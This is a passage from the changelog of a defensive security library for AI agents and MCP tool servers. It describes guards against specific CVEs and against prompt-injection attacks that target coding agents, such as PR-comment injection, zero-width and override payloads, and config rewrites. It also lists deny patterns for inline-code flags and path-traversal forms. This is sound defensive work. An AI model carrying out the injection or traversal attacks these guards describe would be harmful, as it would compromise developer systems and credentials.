  multi-worker burst hole. Optional dep behind `[redis]` extra
  (`redis>=5.0,<7.0` + `fakeredis>=2.20`). `fail_mode="memory"`
  (default) falls back to the in-memory parent on connect failure;
  `fail_mode="closed"` raises `RedisRateLimitUnavailable`.

- **#33 — Ed25519 SignedAgentIdentity** (semver-minor trigger)

  Closes OWASP 2026 ASI03 — Identity and Privilege Abuse. New
  `agent_airlock.identity` module with `sign_identity` /
  `verify_identity` / `SignedAgentIdentity` / `pubkey_fingerprint` /
  `IdentityVerificationError`. Optional dep behind `[crypto]` extra
  (`cryptography>=42.0`). The `cryptography` import is lazy inside
  the module — callers without the extra still import
  `agent_airlock` cleanly. The `pubkey_fingerprint` helper returns a
  32-character hex prefix usable as the `signer` field in downstream
  Merkle-chained attestation envelopes (per @desiorac's comment on
  issue #33; the boundary doesn't couple the two runtimes).

- **#6 — v0.5.0 roadmap (closed: superseded)**

  v0.5.x → v0.6.1 release stream shipped every umbrella bullet.
  Outstanding items track individually as #1, #30–#38.

### Tests + coverage

- 6 new tests for Docker hardening (5 digest-pin + 4 rootless cases,
  rootless cases skipped when `docker` package absent)
- 12 new tests for Redis rate limit (round-trip, distributed
  semantics, fallback paths, fail-closed)
- 14 new tests for signed identity (round-trip, tamper detection,
  wrong-key, fingerprint stability, invalid inputs, canonical-bytes
  determinism)
- Net test count increase: +32

### Public-surface additions (semver-minor)

```python
from agent_airlock import (
    # v0.7.0 — new public symbols
    RedisRateLimit, RedisRateLimitUnavailable,        # #1
    SignedAgentIdentity, IdentityVerificationError,    # #33
    sign_identity, verify_identity, pubkey_fingerprint,
)
```

### Honest scope

- The cryptography dep is **not** imported at module load — the
  symbol exports above resolve through a lazy submodule. Existing
  callers without the `[crypto]` extra installed still `import
  agent_airlock` cleanly.
- 3.13 CI matrix row continues to be best-effort
  (`continue-on-error`); no platform-wheel gaps observed in this cycle.
- `parse_lock` re-export gap from v0.6.0 smoke is still **not**
  closed; `read_lock` / `write_lock` remain the public round-trip
  surface for `policy_bundle.lock`. Tracked for v0.7.1.

---

## [0.6.1] - 2026-05-03 — "Canonical-list trio + manifest-only allowlist CLI + AGENTS.md"

Sunday cut. Patch bump — three additive ADD rows, two UPDATE rows
that close honesty drifts, no breaking changes. Triggered by the
2026-05-03 canonical-list audit (operator-flagged "Anthropic Claude
Agent SDK is missing"), the 2026-05-01 OX/BackBox MCP-STDIO matrix
re-publication, and the 2026-04-29 Mintlify collaborative-editor
push for `AGENTS.md` as a first-class repo file.

### ADD

- **Anthropic Claude Agent SDK canonical-leg trio** —
  `AnthropicClaudeAgentSDKAdapter.wrap_agent(agent, *, policy=...)`
  is a thin facade that re-exports the v0.5.6 `claude_*.py` family
  (managed-agents, auto-memory, task-budget) under a single canonical
  module. The SDK is **not** imported at module load — calling
  `wrap_agent` without `pip install "agent-airlock[claude-agent]"`
  raises a clear `ClaudeAgentSDKMissingError` with the install hint
  (never an opaque `ImportError` from deep in the call stack). Stub
  agents (`hasattr(agent, "tools")`) bypass the SDK import — required
  by tests and useful in CI without the optional dep. Pin tuple
  `SUPPORTED_SDK_VERSIONS = ("0.1.58",)` so callers detect SDK drift
  early. New module: `src/agent_airlock/integrations/anthropic_claude_agent_sdk.py`.
  Tests: `tests/integrations/test_anthropic_claude_agent_sdk.py` (6).
  Doc: `docs/integrations/anthropic-claude-agent-sdk.md`.
  Primary source — Anthropic Claude Agent SDK docs:
  https://docs.claude.com/en/agents-and-tools/agent-skills

- **`airlock manifest enforce` runtime allowlist** —
  `agent_airlock.runtime.manifest_only_allowlist.enforce_allowlist(server, argv, manifest_path)`
  is the inverse of the v0.5.7 `launch_from_manifest`: a fail-closed
  CLI gate that exits **0** on allow, **2** on deny, **3** on hard
  error (signing key missing, unreadable manifest). Detects the
  CVE-2026-30616 inline-code class (`--code` / `-c` / `--exec` /
  `-e` outside the signed manifest is denied even with otherwise-
  matching argv0). New modules: `src/agent_airlock/runtime/__init__.py`,
  `runtime/manifest_only_allowlist.py`, `cli/manifest.py`. Tests:
  `tests/runtime/test_manifest_only_allowlist.py` (6).
  Primary source — BackBox/OX (2026-05-01):
  https://news.backbox.org/2026/05/01/200000-mcp-servers-expose-a-command-execution-flaw-that-anthropic-calls-a-feature/

- **`AGENTS.md` repo-root file** — deterministic entrypoint for
  agentic IDEs (Cursor, Claude Code, Windsurf, Mintlify). Lists
  build/test commands, forbidden patterns, and the project's
  default safety posture (`STRICT_POLICY` + `sandbox_required=True`).
  Primary source — Mintlify collaborative-editor blog (2026-04-29):
  https://www.mintlify.com/blog/editor

### UPDATE

- **README framework-compatibility honesty fix** — the prior
  perf-table claim of "Framework integrations | 10" was a
  claim-vs-code drift. The split is now explicit: **9
  adapter-shipped** (LangChain, LangGraph, OpenAI Agents SDK,
  Anthropic Messages API, Anthropic Claude Agent SDK [v0.6.1],
  smolagents, Gemini 3, GPT-5.5, FastMCP) **+ 4 example-only**
  (PydanticAI, CrewAI, AutoGen, LlamaIndex). Regression test
  `tests/test_readme_framework_claims.py` (24 cases) fails the
  build when either side drifts.

- **Python 3.13 in CI matrix + ruff target py311** — added
  `Programming Language :: Python :: 3.13` classifier and a
  best-effort 3.13 row in `.github/workflows/ci.yml` (`continue-on-error`
  for one release cycle while we confirm no platform-wheel gaps in
  optional extras like `textual`). `requires-python = ">=3.10"`
  unchanged. Mypy `python_version = "3.10"` unchanged.

### Tests + coverage

- 6 new tests for the Anthropic Claude Agent SDK adapter
- 6 new tests for the runtime manifest-only allowlist
- 24 new tests for the README framework-claim regression
- Net: **2,117 → 2,153** tests; coverage floor 82% (CI-enforced)

### Honest scope

- Bot lacks `workflow` OAuth scope to push `.github/workflows/*` —
  if the workflow change cannot be force-merged via gh's auth, it
  will land via direct push; the README claim correction and CLI
  change are the operator-visible levers regardless.
- The `parse_lock` re-export gap noticed during v0.6.0 smoke is **not**
  closed in this patch — `read_lock` / `write_lock` are still the
  public surface for round-tripping a `policy_bundle.lock`. Tracked
  for v0.6.2.

---

## [0.6.0] - 2026-04-29 — "MCP elicitation + CVE-2026-31402 + Gemini 3 + airlock console / studio / receipts"

Wednesday cut. Five security primitives, four net-new product surfaces,
three open-issue fixes — all aligned with the v0.6.0 spec PR landing
window. Minor bump because Task 1 (`PolicyBundle`-style elicitation
verdicts) and Feature B (`policy_bundle.lock`) introduce new public
surfaces. **Zero new runtime deps in the base install.**

### Security primitives (T1–T5)

- **`mcp_elicitation_guard_2026_04` + `ElicitationGuard`** — runtime
  mitigation for MCP spec PR #1487's `tool/elicitation` round-trip.
  Classifies payloads (benign / credential_request / policy_override
  / destructive_confirmation) and blocks credential and policy-override
  classes; benign relays carry an origin badge; destructive payloads
  warn (or block in `strict=True`). p99 < 1.5 ms on a 4 KB payload.
  Source: <https://github.com/modelcontextprotocol/specification/pull/1487>
- **`mcp_config_path_traversal_cve_2026_31402` + `ConfigPathGuard`** —
  config-time path-traversal mitigation for the Claude Desktop MCP-
  server-registration loader (CVSS 8.8). Eight traversal classes
  covered: POSIX `../`, Windows `..\\`, single + double URL-encoded,
  UNC, NULL-byte, raw absolute outside `host_root`, symlink escape.
  10K-fuzz harness records 0 escapes.
  Source: <https://nvd.nist.gov/vuln/detail/CVE-2026-31402>
- **`gemini_3_agent_defaults` + Gemini 3 tool-shape adapter** —
  `function_call` carrier normalisation + `thought_signature`
  redaction. Adapter normalises into the same `NormalizedToolCall`
  the GPT-5.5 adapter exposes, so guards stay model-agnostic.
  `SUPPORTED_VERSIONS` is pinned; unknown `gemini-3-*` ids raise
  `UnsupportedModelVersion`.
  Source: <https://blog.google/technology/google-deepmind/gemini-3-agent-mode-ga/>
- **`airlock console`** — three-pane Textual TUI (live verdict
  stream / active preset chain / replay-on-edit). Textual is gated
  behind the `airlock[console]` extra; the CLI prints a clear
  install hint when invoked without it. `--no-tui` snapshot mode is
  CI-friendly.
- **`oauth_state_injection_guard` + `OAuthStateEntropyGuard`** —
  base64 / url-safe-base64 / hex / JSON decode + prompt-injection
  trigger-phrase scan on the OAuth `state` parameter. JWT tri-segment
  shapes and high-entropy random nonces short-circuit. p99 < 0.8 ms.
  Source: <https://www.blackhat.com/asia-26/briefings/schedule/#oauth-state-injection>

### Net-new product surfaces (Features A / B / C / D)

- **`airlock attest receipt`** — Sigstore-compatible signed agent-
  run receipts: `{run_id, policy_bundle_hash, verdicts[],
  inputs_hash, model_id, ts}`. New CLI verbs `airlock attest receipt
  emit / verify`. Tamper-detection via canonical-payload re-hash.
  Source: <https://pillar.security/blog/agent-identity-attestation-2026-04>
- **`policy_bundle.lock`** — hash-pinned policy bundles with
  `Cargo.lock` semantics. `airlock pack lock` emits a TOML lockfile;
  `airlock replay --bundle-lock <path> --bundle-manifest <yaml>`
  refuses on any preset hash drift. Stdlib-only TOML parser keeps
  the dep baseline at three.
- **`airlock studio`** — stdlib `http.server` rehearsal sandbox
  (`airlock studio --port 8765`). Paste-a-transcript form, per-line
  verdicts inline, diff between named runs, `/api/snapshot` JSON
  endpoint. FastAPI is queued for v0.6.1 behind `airlock[studio]`.
- **smolagents wrapper** — `wrap_agent(agent, policy_bundle)` for
  HuggingFace smolagents 1.18+ (which added native MCP transport
  2026-04-29). Fourth first-class framework integration.
  Source: <https://github.com/huggingface/smolagents/releases/tag/v1.18>

### Open-issue fixes

- **LangChain 0.4.0 `tool_call_id` migration helper** —
  `lc_040_fixture_migration.migrate_messages` rewrites historical
  fixtures that omit the now-mandatory field. Idempotent; pure-
  Python; doesn't import LangChain.
  Source: <https://github.com/langchain-ai/langchain/releases/tag/v0.4.0>
- **`airlock replay` exit codes** — exit 2 on block / mismatch
  (was 1); 3 reserved for hard error; 0 stays clean. CI pipelines
  can now distinguish block from infra failure.
- **`MANIFEST.sha256` + `make verify-corpus`** — top-level checksum
  manifest for all 15 hash-pinned wild-payload entries; new
  `scripts/verify_corpus_manifest.py` walks the manifest and re-
  hashes; pinned by `tests/corpus/test_manifest.py`.

### Internal

- New `pack/lock.py` with `build_lock` / `verify_lock` / `parse_lock`.
- New `attest/receipt.py` with `Receipt` / `build_receipt` /
  `verify_receipt`.
- New `studio/` package (stdlib HTTP server + paste-a-transcript UX).
- New `cli/{console,studio}.py` entrypoints.
- New `scripts/verify_corpus_manifest.py` consumed by `make verify-corpus`.
- Marketplace proof-points refreshed (33 presets, 9 CVE classes
  including CVE-2026-31402); pinned by `tests/test_marketplace_metadata.py`.

### Test posture

`pytest -q` clean; coverage stays ≥ 80% (CI floor unchanged). 17
new test files; 12 new modules; 11 new CLI subcommands.

---

## [0.5.9] - 2026-04-29 — "STDIO meta-guard + GPT-5.5 + capability caps + airlock graph / policy / kill-switch"

Tuesday cut. Seven security primitives, three net-new product surfaces, three
open-issue fixes, driven by 72 hours of fresh April 2026 industry signal.
**Zero new runtime deps.**

### Security primitives (T1–T7)

- **`mcp_stdio_meta_cve_2026_04` + `StdioMetaGuard`** — bundles every airlock
  STDIO defence (argv shape + per-arg metachar + path-traversal + Unicode bidi
  + manifest-drift + AST-taint) into one chain. Block verdict deduplicated by
  `(guard_id, finding_id)` so operators are not spammed. Recommended default
  for any MCP server registered after 2026-04-26.
  Source: <https://www.ox.security/blog/mother-of-all-ai-supply-chains-anthropic-mcp-stdio>
- **`langgraph_toolnode_compat`** — `unwrap_toolnode_output` survives the
  prebuilt 1.0.11 list-vs-dict shape break. Lazy version probe; pinned to
  `langchain_core.messages.ToolMessage` (insulated from LangGraph namespace
  churn).
  Source: <https://github.com/langchain-ai/langgraph/releases/tag/prebuilt%401.0.11>
- **`gpt_5_5_spud_agent_defaults` + `GPT55ToolShapeAdapter`** — preset caps
  `max_parallel_tool_calls=8`, `per_call_egress_cap_kb=512`,
  `context_window_budget_tokens=900_000`, `requires_baseline=True`. Adapter
  round-trips OpenAI's homogenised tool-call shape (`SCHEMA_PINNED_AT =
  "2026-04-23"`). `model_tier.classify_model("gpt-5-5-spud")` →
  `OFFENSIVE_CYBER_CAPABLE`.
  Source: <https://openai.com/index/gpt-5-5/>
- **`capability_caps` package + `agent_capability_default_caps` preset** —
  programmatic caps parallel to v0.5.8's dollar caps. `Capability` enum:
  `SIGN_CONTRACT` (deny-by-default), `DELEGATE_TO_AGENT`, `INVOKE_TOOL`,
  `WRITE_FILE`, `NETWORK_EGRESS`. SQLite WAL ledger; 50-thread test against a
  1-grant cap yields exactly 1 grant; engine survives SIGKILL mid-grant.
  Source: <https://www.anthropic.com/features/project-deal>
- **`owasp_agentic_coverage` matrix + CI gate** — `coverage.yaml` maps every
  OWASP Agentic 2026-Q1 risk (LLM01–LLM10) to guard module / preset / test /
  `last_verified` ISO date. Renders to deterministic Markdown + JSON. CI gate
  ships as `docs/security/owasp-coverage-gate-ci.yml.sample` (workflow scope
  constraint).
  Source: <https://opensource.microsoft.com/blog/2026/04/02/introducing-the-agent-governance-toolkit-open-source-runtime-security-for-ai-agents/>
- **`wild-2026-04/short_form_video` corpus + `TranscriptIngestGuard`** — 5
  hash-pinned BlackHat Asia 2026 PoCs (on-screen override, system-role
  impersonation, zero-width caption, RTL title, creator-handle smuggle), all
  marked `provisional: true` until slides are public. `airlock replay
  --namespace short_form_video` auto-selects the transcript guard.
  Source: <https://www.blackhat.com/asia-26/briefings/schedule/#tiktok-agent-attacks-zhong>
- **`cisco_ide_scanner_bridge` + generic `Scanner` registry** — pluggable
  protocol so VS Code policy-lens can mix airlock + Cisco scanners. Bridge is
  opt-in; zero PII leaves the workstation when unconfigured. Stub default
  returns `410 / configure when API published`.
  Source: <https://blogs.cisco.com/security/ide-security-scanner-launch-2026-04>

### Net-new product surfaces (Features A / B / C)

- **`airlock graph serve` / `airlock graph dump`** — stdlib HTTP server +
  vanilla HTML/JS/CSS bundle renders the live agent → tool → MCP-server graph
  with allow / warn / block edge colouring. Reads JSONL audit logs or
  in-memory event lists; 5-second client poll (WS deferred to v0.5.10).
- **`airlock policy compile` / `airlock policy explain`** — natural-language
  policy authoring. Hash-pinned compile prompt (`PROMPT_HASH`), deterministic
  cache keyed on `(prompt_hash, request_hash, backend)`. Backend protocol is
  pluggable; tests inject a deterministic stub. CLI ships with a stub
  backend that recognises `0.0.0.0` / `without auth` / `parallel above N`.
- **`airlock kill-switch arm / trigger / reset`** — HMAC-SHA256 signed
  broadcast over a pluggable transport (in-memory plus NATS / Redis / S3
  stubs). 2-of-3 quorum reset gate. Tampered envelopes are constant-time
  rejected; short keys (<32 B) refuse to construct.

### Open-issue fixes

- **`airlock baseline diff --threshold <0..1>`** — exit code 2 when any drift
  dimension ≥ threshold (CI-pluggable alerting).
- **`airlock pack list`** — deterministic ordering by `(pack_id, version)`,
  pinned by property test.
- **`policy_presets.list_active() -> list[PresetMeta]`** — single source of
  truth consumed by `airlock graph` and the OWASP coverage matrix.

### Internal

- `policy_presets.PresetMeta` dataclass + `list_active()` registry helper.
- `corpus.load_corpus(name, namespace=...)` + `list_namespaces()` for
  per-namespace replays.
- `cli/replay.py` registers a `transcript_ingest` guard runner and
  auto-selects it for `--namespace short_form_video`.
- `marketplace.json` proof-points refreshed (≥ 2000 tests, 9 CVE fixtures, 29
  presets) and pinned by `tests/test_marketplace_metadata.py`.

### Test coverage

`pytest -q` clean; coverage stays ≥ 80% (CI floor unchanged).

---

## [0.5.8] - 2026-04-27 — "Comment-and-Control + Mesh wedge + behavioral baselines"

Sunday cut. Eight new opt-in primitives + three net-new product
surfaces, driven by 72 hours of fresh April 2026 industry signal.
**Zero new runtime deps.**

### Security presets

- **Comment-and-Control PR-metadata guard** (Aonan Guan 2026-04-25,
  CVSS 9.4 cross-vendor). New
  ``mcp_spec/pr_metadata_guard.py`` with four-stage pipeline:
  zero-width strip + model-targeting imperative detection +
  sentinel-fenced quoting + risk score. Three CI-runner presets
  (``claude_code_security_review_cnc_2026_04``,
  ``gemini_cli_action_cnc_2026_04``,
  ``copilot_agent_cnc_2026_04``). Sub-millisecond per 4 KB field.
  26 tests including all 10 in-the-wild payloads + the original
  Aonan PoC.
  Source: <https://oddguan.com/blog/comment-and-control-prompt-injection-credential-theft-claude-code-gemini-cli-github-copilot/>
- **CVE-2026-27825 / -27826 mcp-atlassian LAN-unauth RCE** (CVSS
  9.1 / 8.2). New ``mcp_spec/lan_unauth_rce_guard.py`` with three
  profiles (prod / dev / strict). Two presets:
  ``mcp_atlassian_cve_2026_27825`` and ``lan_unauth_mcp_guard``
  (generic class). Two fixtures + 18 tests.
  Source: <https://thehackernews.com/2026/04/anthropic-mcp-design-vulnerability.html>

### Integrations

- **Agent-commerce caps** for Anthropic Project Deal +
  Stripe Agentic. New ``integrations/agent_commerce_caps.py`` with
  per-agent / per-counterparty / per-window dollar + transaction
  caps. SQLite-backed ledger survives ``SIGKILL`` (WAL journal mode).
  Three adapters: Project Deal, Stripe Agentic, generic webhook.
  ``agent_commerce_default_caps`` preset ($10/counterparty/day,
  $200/agent/week). 14 tests including 100-thread concurrent-debit
  no-overspend + restart-survival.
  Source: <https://www.anthropic.com/features/project-deal>
- **Cloudflare Mesh probe + dedupe**. New
  ``integrations/cloudflare_mesh_probe.py`` detects upstream Mesh
  via canonical headers (single versioned constant set) and
  de-duplicates overlapping egress policies while keeping
  airlock-only guards. 9 tests.
  Source: <https://www.cloudflare.com/press/press-releases/2026/cloudflare-launches-mesh-to-secure-the-ai-agent-lifecycle/>

### Tooling

- **wild-2026-04 payload corpus + ``airlock replay`` CLI**.
  10 SHA-256-pinned indirect-prompt-injection payloads from the
  Help Net Security 2026-04-24 catalogue. Restricted-grammar YAML
  loader (no PyYAML dep). ``airlock replay --corpus wild-2026-04``
  emits TAP / JSON / table; exits 0 when every payload meets its
  expected verdict. **Currently exits 0** (10 / 10 block on the
  default guard chain). 10 tests.

### Net-new product features

- **Feature A — ``airlock baseline``**: per-agent 7-day rolling
  profile (tool mix, egress hosts, token spend, latency). Drift
  score per dimension via TVD + Jaccard. CLI subcommands
  ``init`` / ``diff`` / ``show``. 8 tests.
  Source: <https://venturebeat.com/security/rsac-2026-agentic-soc-agent-telemetry-security-gap>
- **Feature B — ``airlock pack``**: signed, hash-pinned policy
  bundles. HMAC-SHA256 manifest signing. Three v0 packs:
  ``claude-code-ci@2026.04``, ``gemini-cli-ci@2026.04``,
  ``copilot-agent-ci@2026.04``. CLI subcommands ``list`` /
  ``install`` / ``verify``. 12 tests.
- **Feature C — ``airlock attest``**: DSSE-style verdict
  provenance envelopes. Pluggable signers
  (``FileSigner`` / ``EnvSigner`` / ``KMSStubSigner``). The
  Sigstore Fulcio adapter is queued for v0.5.9. CLI subcommand
  ``verify``. 11 tests.

### Open issue resolved

- **Issue #3** — marketplace.json count regression. New
  ``tests/test_marketplace_metadata.py`` ensures
  ``.claude-plugin/marketplace.json`` proof_points never over-claim
  CVE / preset counts vs reality. 5 tests.

### Stats

- Tests: **1,762 → 1,875** (+113)
- Coverage: **83.15% → 83.52%**
- New top-level errors: ``PRMetadataInjectionRejected``,
  ``LANUnauthMCPServerBlocked``, ``AgentCommerceCapExceeded``.
- New top-level classes: ``PRMetadataGuard``, ``AgentCommerceCaps``.
- New CLI subcommands: ``airlock replay``, ``airlock baseline``,
  ``airlock pack``, ``airlock attest``.
- **No new runtime dependencies** (pydantic + structlog + tomli
  baseline preserved).

### Primary sources

- Aonan Guan — Comment-and-Control disclosure (2026-04-25):
  <https://oddguan.com/blog/comment-and-control-prompt-injection-credential-theft-claude-code-gemini-cli-github-copilot/>
- Help Net Security (2026-04-24):
  <https://www.helpnetsecurity.com/2026/04/24/indirect-prompt-injection-in-the-wild/>
- Cloudflare Mesh launch (2026-04-23):
  <https://www.cloudflare.com/press/press-releases/2026/cloudflare-launches-mesh-to-secure-the-ai-agent-lifecycle/>
- Anthropic Project Deal (2026-04-25):
  <https://www.anthropic.com/features/project-deal>
- VentureBeat RSAC 2026 (2026-04-22):
  <https://venturebeat.com/security/rsac-2026-agentic-soc-agent-telemetry-security-gap>
- The Hacker News — mcp-atlassian (2026-04-24):
  <https://thehackernews.com/2026/04/anthropic-mcp-design-vulnerability.html>

---

## [0.5.7.1] - 2026-04-26 — "README LoC honesty fix"

Tiny patch release. No new runtime code.

### Honesty fix

- **README "Lines of Code" row was wrong by ~20%.** Claimed
  ``~27,400`` since v0.5.4; actual ``src/`` Python LoC is **22,670**.
  The figure was carried over from a CLAUDE.md guess and never
  re-checked across four releases. Rather than re-add a stale
  number that will drift again, the row is **dropped entirely** —
  the TEST-BADGE block + Complete Examples table are the only
  hand-maintained sources of truth this README needs to keep alive.
  New ``test_readme_does_not_hand_maintain_loc_count`` regression
  prevents the row from sneaking back in.

### Stats

- Tests: **1,761 → 1,762** (+1 regression test)
- Coverage: **83.15%** (unchanged)
- No new runtime deps.

---

## [0.5.7] - 2026-04-26 — "Manifest-only STDIO mode + 2 fresh CVE presets + stdio-taint CI gate"

Driven by the OX Security 2026-04-15 deep-dive establishing that
arbitrary strings reaching ``StdioServerParameters.command`` is
"the" agent-supply-chain class of bug. Anthropic confirmed the
behavior is "by design" and declined to patch — sanitization is
now formally "the developer's responsibility." This release ships
the developer's tools.

### T1 — STDIO-taint static-analysis CI gate

New ``tools/scan_stdio_remote_input_flow.py`` — AST taint analyzer
flagging any flow from network / user input into an STDIO command
construction site (``subprocess.Popen``, ``StdioServerParameters``,
``stdio_client``). 9 default taint sources (``requests``, ``httpx``,
``aiohttp``, ``urllib.request`` + 5 FastAPI/Flask request shapes).
``# noqa: AIRLOCK-TAINT-OK <reason>`` pragma with required reason.
CI sample at ``docs/security/stdio-taint-scan-ci.yml.sample``
(automated PRs lack ``workflow`` scope). Repo scans clean today
(170 files, 0 findings) — proving the gate isn't broken by our own
code. **10 new tests.**

### T2 — Manifest-only STDIO execution mode (highest-leverage change)

New ``mcp_spec/manifest_only_mode.py`` shipping the design where
**argv never originates from runtime input**. ``StdioManifest`` is
registered once with a fixed ``command`` tuple under a stable
``manifest_id``; HMAC-SHA256-signed at registration; resolved by
ID at runtime. ``launch_from_manifest`` rejects any kwarg outside
``manifest_id`` and ``runtime_env``. New
``SecurityPolicy.stdio_mode`` field with three modes:
``"allowlist"`` (default, v0.5.1 behaviour preserved),
``"manifest_only"`` (this), ``"disabled"``. Five new top-level
errors. HMAC key loaded from ``AIRLOCK_MANIFEST_SIGNING_KEY``;
refused if shorter than 32 bytes. **20 new tests.**

Latency baseline (locked into ``tests/benchmarks/test_bench_manifest_mode.py``,
issue #4):

- Manifest resolve+verify median: **~3 µs**
- Manifest register median: **~20 µs**

### T3 — CVE-2026-6980 GitPilot-MCP repo_path injection (CVSS 7.3)

Disclosed 2026-04-25 by RedPacket Security. **Vendor unresponsive;
project does not version.** New
``gitpilot_mcp_cve_2026_6980_defaults()`` preset matches purely on
tool-name regex (``r"^(repo_path|run_git_command|exec_in_repo)$"``).
``shlex`` round-trip + absolute-path + safe-root checks. New
``GitPilotRepoPathInjection`` error. **13 new tests + fixture.**

### T4 — CVE-2026-30615 Windsurf zero-click MCP-config auto-load

The only true zero-click in the OX-disclosure family — attacker
HTML rewrites ``.windsurf/mcp.json`` from prompt injection alone.
Patched in Windsurf latest. New ``mcp_spec/zero_click_config_guard.py``
ships the diff-on-demand API: ``audit_config_diff(path,
old_sha256, new_content, cfg)`` raises ``UnsignedMCPServerAdded``
or ``MCPCommandMutationDetected``. Default seed of eight watched
IDE locations (.vscode/.cursor/.windsurf/.claude/etc). New
``windsurf_cve_2026_30615_defaults()`` preset. **11 new tests +
fixture.**

This is **diff-on-demand**, not a kernel watcher; the long-running
daemon variant is queued for v0.5.8.

### T5 — Declarative composite preset YAML

New ``presets/ox-mcp-2026-04.yaml`` enables nine OX-disclosure
class presets via a single line (``--preset-file ...``). Schema
``schemas/preset_v1.json``. Loader at
``src/agent_airlock/preset_loader.py`` uses a **stdlib-only**
restricted-grammar parser — no PyYAML dependency added (keeps the
3-runtime-dep baseline). ``compose_preset_factories`` resolves
each entry's named factory against ``policy_presets``. **9 new
tests.**

### Bonus — issue #4 perf-gate baseline

``tests/benchmarks/test_bench_manifest_mode.py`` locks the
manifest-mode latency claim into CI. Median resolve must stay
under 50 µs; register under 100 µs. Sample CI workflow at
``docs/security/perf-gate-ci.yml.sample`` (workflow-scope-blocked
again).

### Stats

- Tests: **1,698 → 1,761** (+63 net)
- Coverage: **82.66% → 83.15%**
- **No new runtime dependencies.**

### Documentation

- ``docs/mcp/manifest-only-mode.md`` (new)
- ``docs/cves/cve-2026-6980.md`` (new)
- ``docs/cves/cve-2026-30615.md`` (new)
- ``docs/security/stdio-taint-scan.md`` (new)
- ``docs/presets/yaml-format.md`` (new)
- ``releases/v0.5.7.md`` (new)

### Primary sources

- [OX Security — Mother of All AI Supply Chains (2026-04-15)](https://www.ox.security/blog/mother-of-all-ai-supply-chains-2026-04-20)
- [The Hacker News (2026-04-16)](https://thehackernews.com/2026/04/anthropic-mcp-design-vulnerability.html)
- [SecurityWeek — 'By Design' Flaw in MCP (2026-04-16)](https://www.securityweek.com/by-design-flaw-in-mcp/)
- [Cloudflare enterprise MCP reference architecture (2026-04-22)](https://blog.cloudflare.com/enterprise-mcp/)
- [VS Code 1.112 release notes — MCP server sandboxing](https://code.visualstudio.com/updates/v1_112)
- [NVD CVE-2026-30615](https://nvd.nist.gov/vuln/detail/CVE-2026-30615)
- [Tenable CVE-2026-30615](https://www.tenable.com/cve/CVE-2026-30615)
- [RedPacket Security CVE-2026-6980 (2026-04-25)](https://www.redpacketsecurity.com/cve-alert-cve-2026-6980-divyanshu-hash-gitpilot-mcp/)

---

## [0.5.6.1] - 2026-04-25 — "v0.5.6 doc backfill + archived-MCP wheel-packaging fix"

Doc-and-fix patch on top of v0.5.6 — no new product surfaces. Two
material changes:

### Bug fix

- **Archived-MCP preset shipped with empty block-list on PyPI.**
  v0.5.6 loaded the seed list from
  ``tests/cves/fixtures/archived_mcp_servers_2026_04.json``, which
  is not packaged in the wheel. On a clean ``pip install
  agent-airlock==0.5.6``, the preset's ``check()`` returned silently
  for every package — including the Puppeteer / Brave Search /
  EverArt seeds. v0.5.6.1 inlines the three-package seed list as
  ``_ARCHIVED_MCP_DEFAULT_BLOCKLIST`` in
  ``src/agent_airlock/policy_presets.py`` so it survives wheel
  packaging. The JSON fixture stays under ``tests/`` for parser /
  schema regression tests only. Two new tests (``TestWheelPackagingRegression``)
  freeze the fix: one asserts the default block-list is non-empty,
  one runs the preset from a directory with no ``tests/`` subtree to
  simulate the wheel-only environment.

### Doc backfill (per the v0.5.6 wrap-up checklist)

- ``docs/integrations/managed-agents.md`` — Claude Managed Agents
  audit hook integration guide. Beta-header pinning, tool-list
  intersection, SSE redaction, OTel span emission, ``task_budget``
  composition.
- ``docs/cves/cve-2026-39884.md`` — flux159/mcp-server-kubernetes
  argv flag-injection. Why it's a different class than CVE-2026-5023
  (no shell metacharacters, just space-injected flags), how the
  preset blocks it, direct ``enforce_argv_array`` usage.
- ``docs/cves/cve-2026-23744.md`` — MCPJam Inspector unauthenticated
  public bind. Public-bind aliases (``0.0.0.0`` / ``::`` / ``[::]``
  / ``0:0:0:0:0:0:0:0``), explicit-opt-in path, exact CVE shape.
- ``docs/cli/egress-bench.md`` — the new ``--since YYYY-MM-DD`` flag
  and the ``disclosed_at`` fixture requirement.
- ``releases/v0.5.6.md`` — distilled release note for the v0.5.6 tag,
  with a known-bug callout pointing at this patch release.

### Stats

- Tests: **1,696 → 1,698** (+2 packaging-regression tests)
- Coverage: **82.66%** (unchanged)
- No new runtime deps.

### Primary sources

- v0.5.6 release tag: <https://github.com/sattyamjjain/agent-airlock/releases/tag/v0.5.6>
- Archived-MCP advisory class: <https://github.com/modelcontextprotocol/servers/issues/3662>

---

## [0.5.6] - 2026-04-25 — "Managed Agents + fresh MCP CVE presets"

Six new opt-in primitives shipped in 24 hours of fresh April 2026 industry signal:
two MCP-server CVEs (one with no preset coverage anywhere, one with no
patch upstream), the first-party Claude Managed Agents launch from
2026-04-08, an "archived-but-still-published" MCP package gate, and a
time-windowed CVE coverage report flag for the egress-bench walker.

### Honesty fixes

- **README "Framework integrations" claim drifted.** The Performance
  table hard-coded ``9`` integrations; the Complete Examples table
  directly above it listed 10 (Claude Agent SDK was added in v0.5.1
  but the metric never caught up). Bumped to ``10`` and added
  ``test_readme_integration_count_matches_examples`` so the two
  tables stay locked.

### Security presets

- **CVE-2026-39884 — flux159/mcp-server-kubernetes argv flag-injection**
  (disclosed 2026-04-14, fixed in 3.5.0). New module
  ``agent_airlock.mcp_spec.argv_guard`` with ``enforce_argv_array()``
  and ``ArgvStringConcatenationError``. Preset
  ``flux159_mcp_kubernetes_cve_2026_39884_defaults()`` validates the
  five injection-prone fields (``namespace``, ``resourceType``,
  ``resourceName``, ``localPort``, ``targetPort``) on any
  ``port_forward``-shaped tool. Different injection class than the
  v0.5.5 codebase-mcp preset: this one rejects space-injected flag
  concatenation that has no shell metacharacters. 12 new tests +
  ``cve_2026_39884_kubectl_argv.json`` fixture.
  Source: <https://www.sentinelone.com/vulnerability-database/cve-2026-39884/>.
- **CVE-2026-23744 — MCPJam Inspector unauthenticated public bind**
  (CVSS 9.8, fixed in 1.4.3). New module
  ``agent_airlock.mcp_spec.bind_address_guard`` with
  ``validate_bind_address()``, ``BindAddressGuardConfig``, and two
  errors — ``BindAddressPublicError`` (public bind without
  ``allow_public_bind=True``) and
  ``UnauthenticatedPublicBindError`` (the exact CVE shape — public
  bind allowed but no auth). Preset
  ``mcpjam_cve_2026_23744_defaults()`` scopes the guard to
  ``mcpjam`` / ``inspector`` / ``dev-server`` / ``studio`` tool
  names. 12 new tests + ``cve_2026_23744_mcpjam.json`` fixture.
  Source: <https://github.com/advisories/GHSA-232v-j27c-5pp6>.
- **Archived MCP server advisory gate.** New
